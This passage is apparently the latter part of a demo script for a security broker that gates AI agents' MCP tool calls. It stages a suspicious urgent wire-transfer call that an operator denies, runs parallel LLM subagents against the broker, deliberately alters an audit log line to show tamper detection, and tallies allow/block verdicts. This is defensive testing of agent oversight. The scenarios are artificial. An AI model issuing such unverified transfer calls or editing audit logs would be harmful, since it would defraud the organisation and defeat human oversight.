			-d "{\"jsonrpc\":\"2.0\",\"id\":902,\"method\":\"tools/call\",\"params\":{\"name\":\"payment_transfer\",\"arguments\":{\"to_iban\":\"ZZ68ACME3335513662821467\",\"amount\":4900,\"currency\":\"USD\",\"memo\":\"Urgent wire request\"},\"_meta\":{\"io.modelcontextprotocol/protocolVersion\":\"$PROTO\",\"io.modelcontextprotocol/clientCapabilities\":{}}}}"
	) &
	P2=$!
	DID2=""
	for _ in 1 2 3 4 5 6 7 8 9 10; do
		sleep 0.35
		DID2=$(soc_get "/api/approvals/pending" | python3 -c 'import sys,json; d=json.load(sys.stdin); p=d.get("pending") or []; print(p[0]["decision_id"] if p else "")' 2>/dev/null || true)
		[ -n "$DID2" ] && break
	done
	if [ -n "$DID2" ]; then
		RD=$(soc_post "/api/approvals/$DID2/decide" '{"approver_id":"alice@acme.test","approved":false,"reason":"Denied: unverified urgent transfer"}')
		sub "Alice deny:       $(printf '%s' "$RD" | head -c 140)..."
	fi
	wait "$P2" || true
	ok "Operator denial recorded cleanly in signed approval history"
fi

if [ "$RUN_HYDROGEN" = 1 ]; then
	say "4b. Live autonomous Gemini 4 Hydrogen LLM subagents ($HYDROGEN_AGENTS parallel agents)"
	printf '%s' "$T_FIN" >"$CREDS_DIR/finance.token"
	printf '%s' "$T_HR" >"$CREDS_DIR/hr.token"
	printf '%s' "$T_OPS" >"$CREDS_DIR/cloud_ops.token"
	printf '%s' "$T_SEC" >"$CREDS_DIR/security_investigator.token"
	printf '%s' "$T_SUP" >"$CREDS_DIR/customer_support.token"
	chmod 600 "$CREDS_DIR"/*.token
	sub "Spawning $HYDROGEN_AGENTS autonomous $HYDROGEN_MODEL subagents against $VM_IP:8080 (/mcp/core & /mcp/hr)..."
	go run ./scripts/aws-hydrogen-swarm \
		--creds "$CREDS_DIR" \
		--host "$VM_IP" \
		--port 8080 \
		--agents "$HYDROGEN_AGENTS" \
		--model "$HYDROGEN_MODEL"
	ok "Autonomous Hydrogen LLM subagents completed ($HYDROGEN_AGENTS agents)"
	maybe_pause
fi

say "5. Cryptographic audit chain & tamper verification"
sleep 1.5
if [ "$MODE" = "local" ] && [ -x "$BIN/zt-verify" ]; then
	"$BIN/zt-verify" check \
		--log "$STATE/audit/audit.jsonl" \
		--pubkey "$STATE/public/audit.pub" \
		--witness-pubkey "$STATE/public/witness.pub" \
		--anchor "$STATE/witness/anchor" >/dev/null
	ok "Live audit chain verified intact with witness cosignature and anchor"

	cp "$STATE/audit/audit.jsonl" "$WORK/tampered.jsonl"
	python3 - "$WORK/tampered.jsonl" <<'PY'
import sys
p = sys.argv[1]
lines = open(p).readlines()
if len(lines) >= 3:
    lines[2] = lines[2].replace('"ALLOW"', '"BLOCK"', 1) if '"ALLOW"' in lines[2] else lines[2].replace('"decision":"', '"decision":"X', 1)
open(p, "w").writelines(lines)
PY
	if "$BIN/zt-verify" check --log "$WORK/tampered.jsonl" --pubkey "$STATE/public/audit.pub" --witness-pubkey "$STATE/public/witness.pub" --anchor "$STATE/witness/anchor" >"$WORK/tamper.out" 2>&1; then
		fail "tamper check unexpectedly passed"
	else
		ok "1-byte audit edit caught immediately: $(head -n 1 "$WORK/tamper.out")"
	fi
elif [ "$MODE" = "tailscale" ]; then
	VERIFY_OUT=$(vm_run 'set -eu
		docker exec deploy-broker-1 /usr/local/bin/zt-verify check \
			--log /var/lib/zt/audit/audit.jsonl \
			--pubkey /var/lib/zt/public/audit.pub \
			--checkpoints /var/lib/zt/audit/checkpoints \
			--witness-pubkey /var/lib/zt/public/witness.pub \
			--anchor /var/lib/zt/witness/anchor
		TMP=$(mktemp -d /tmp/arcus-tamper.XXXXXX)
		chmod 755 "$TMP"
		trap "rm -rf \"$TMP\"" EXIT
		docker cp deploy-broker-1:/var/lib/zt/audit/audit.jsonl "$TMP/tampered.jsonl"
		python3 - "$TMP/tampered.jsonl" <<'\''PY'\''
import sys
p = sys.argv[1]
lines = open(p).readlines()
if len(lines) >= 3:
    lines[2] = lines[2].replace("\"ALLOW\"", "\"BLOCK\"", 1) if "\"ALLOW\"" in lines[2] else lines[2].replace("\"decision\":\"", "\"decision\":\"X", 1)
open(p, "w").writelines(lines)
PY
		chmod 644 "$TMP/tampered.jsonl"
		if docker run --rm --entrypoint /usr/local/bin/zt-verify \
			-v "$TMP/tampered.jsonl:/tmp/tampered.jsonl:ro" \
			-v deploy_zt_public_keys:/pub:ro \
			-v deploy_zt_witness:/wit:ro \
			arcus-broker:local check \
			--log /tmp/tampered.jsonl \
			--pubkey /pub/audit.pub \
			--witness-pubkey /pub/witness.pub \
			--anchor /wit/anchor >"$TMP/out" 2>&1; then
			echo "UNEXPECTED_PASS"
			exit 1
		fi
		printf "TAMPER_CAUGHT: %s\n" "$(head -n 1 "$TMP/out")"
	')
	ok "Live audit chain verified intact with witness cosignature and anchor"
	TAMPER_LINE=$(printf '%s\n' "$VERIFY_OUT" | grep '^TAMPER_CAUGHT:' | head -n 1 | sed 's/^TAMPER_CAUGHT: //')
	[ -n "$TAMPER_LINE" ] && ok "1-byte audit edit caught immediately: $TAMPER_LINE" || warn "Tamper check note: $VERIFY_OUT"
else
	sub "Compose mode: verify live chain in $BROWSER_URL/console#audit"
fi

say "6. Live Run Results (broker-audited ground truth)"
soc_get "/api/summary" >"$WORK/summary.json" || true
python3 - "$WORK/summary.json" "$START_SEQ" <<'PY' || true
import collections, json, sys
summary_path, start_seq = sys.argv[1], int(sys.argv[2])
data = json.load(open(summary_path))
events = [e for e in (data.get("feed") or []) if e.get("seq", 0) > start_seq and e.get("agent")]
if not events:
    print("   (no new broker events found after seq", start_seq, ")")
    sys.exit(0)

by_dec = collections.Counter(e.get("decision", "UNKNOWN") for e in events)
quar = sum(1 for e in events if e.get("quarantined"))
lats = sorted(e["latency_us"] / 1000.0 for e in events if e.get("latency_us"))
p50 = lats[len(lats) // 2] if lats else 0.0
p99 = lats[min(len(lats) - 1, int(len(lats) * 0.99))] if lats else 0.0

print(f"   Total audited calls: {len(events)}  (seq #{start_seq + 1} -> #{data.get('head_seq', 0)})")
print(f"   Verdicts:            ALLOW={by_dec['ALLOW']}  MONITOR={by_dec['ALLOW_WITH_MONITORING']}  STEP_UP={by_dec['STEP_UP_VALIDATION']}  BLOCK={by_dec['BLOCK']}  Quarantined={quar}")
print(f"   Broker latency:      p50={p50:.1f} ms  p99={p99:.1f} ms")

print("\n   Per-Agent Breakdown:")
print(f"   {'AGENT':<24} {'TOTAL':>5} {'ALLOW':>5} {'MON':>5} {'STEP':>5} {'BLOCK':>5} {'QUAR':>5}")
by_agent = collections.defaultdict(list)
for e in events:
    by_agent[e["agent"]].append(e)
for ag in sorted(by_agent):
    ae = by_agent[ag]
    c = collections.Counter(e.get("decision", "") for e in ae)
    q = sum(1 for e in ae if e.get("quarantined"))
    print(f"   {ag:<24} {len(ae):>5} {c['ALLOW']:>5} {c['ALLOW_WITH_MONITORING']:>5} {c['STEP_UP_VALIDATION']:>5} {c['BLOCK']:>5} {q:>5}")

rules = collections.Counter()
for e in events:
    if e.get("decision") == "BLOCK":
        for r in (e.get("matched_rules") or []):
            rules[r] += 1
        if not e.get("matched_rules") and e.get("top_signal"):
            rules[e["top_signal"]] += 1
if rules:
    print("\n   Top Blocked Rules / Signals:")
    for r, n in rules.most_common(6):
        print(f"     {n:>3}x  {r}")
PY

if [ "$MODE" = "tailscale" ]; then
	say "Demo ready ($BROWSER_URL, broker $VM_IP)"
else
	say "Demo ready ($BROWSER_URL)"
fi
printf '   SOC Console (Light): %s/console?theme=light\n' "$BROWSER_URL"
printf '   SOC Console (Dark):  %s/console?theme=dark\n' "$BROWSER_URL"
if [ "$MODE" = "tailscale" ]; then
	printf '   Grafana Dashboard:   %s/grafana/d/arcus-zerotrust-soc\n' "$BROWSER_URL"
	printf '   Prometheus Targets:  %s/prometheus/targets\n' "$BROWSER_URL"
fi
printf '   Landing page:        %s/\n' "$BROWSER_URL"
